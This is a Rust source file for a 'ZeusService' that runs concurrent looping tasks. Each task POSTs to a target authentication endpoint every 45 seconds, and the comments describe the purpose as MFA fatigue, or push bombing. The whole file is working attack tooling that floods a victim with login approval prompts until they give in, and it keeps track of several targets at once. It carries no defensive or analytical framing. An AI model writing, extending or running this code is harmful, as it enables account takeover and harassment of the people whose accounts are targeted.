use anyhow::Result;
use std::sync::{Arc, Mutex};
use std::collections::HashMap;
use tokio::task::JoinHandle;
use wreq as reqwest;

pub struct ZeusService {
    active_attacks: Arc<Mutex<HashMap<String, JoinHandle<()>>>>,
}

impl ZeusService {
    pub fn new() -> Self {
        Self {
            active_attacks: Arc::new(Mutex::new(HashMap::new())),
        }
    }

    pub fn start_attack(&self, target_id: String, target_url: String, attack_type: &str) -> Result<()> {
        let mut attacks = self.active_attacks.lock().unwrap();
        if attacks.contains_key(&target_id) {
            return Ok(());
        }

        let client = reqwest::Client::new();
        let target_url_clone = target_url.clone();
        
        let target_id_clone = target_id.clone();
        let attack_type_clone = attack_type.to_string();
        let task = tokio::spawn(async move {
            loop {
                // Project ZEUS: MFA Fatigue / Push Bombing
                // Repeatedly hit the target auth endpoint to trigger notifications
                match client.post(&target_url_clone)
                     .header("X-Requested-With", "XMLHttpRequest")
                     .header("X-Zeus-Type", &attack_type_clone)
                     .send()
                     .await {
                        Ok(_res) => {
                            tracing::info!("[ZEUS] ⚡️ Prompt Triggered (Type {}): {}", attack_type_clone, target_id_clone);
                        },
                        Err(e) => {
                            tracing::error!("[ZEUS] ❌ Failed to pulse target {}: {}", target_id_clone, e);
                        }
                     }

                tokio::time::sleep(tokio::time::Duration::from_secs(45)).await;
            }
        });

        attacks.insert(target_id, task);
        Ok(())
    }

    pub fn stop_attack(&self, target_id: &str) -> Result<()> {
        let mut attacks = self.active_attacks.lock().unwrap();
        if let Some(handle) = attacks.remove(target_id) {
            handle.abort();
        }
        Ok(())
    }
    
    pub fn get_active_attacks(&self) -> Vec<String> {
        let attacks = self.active_attacks.lock().unwrap();
        attacks.keys().cloned().collect()
    }
}

impl Default for ZeusService {
    fn default() -> Self {
        Self::new()
    }
}
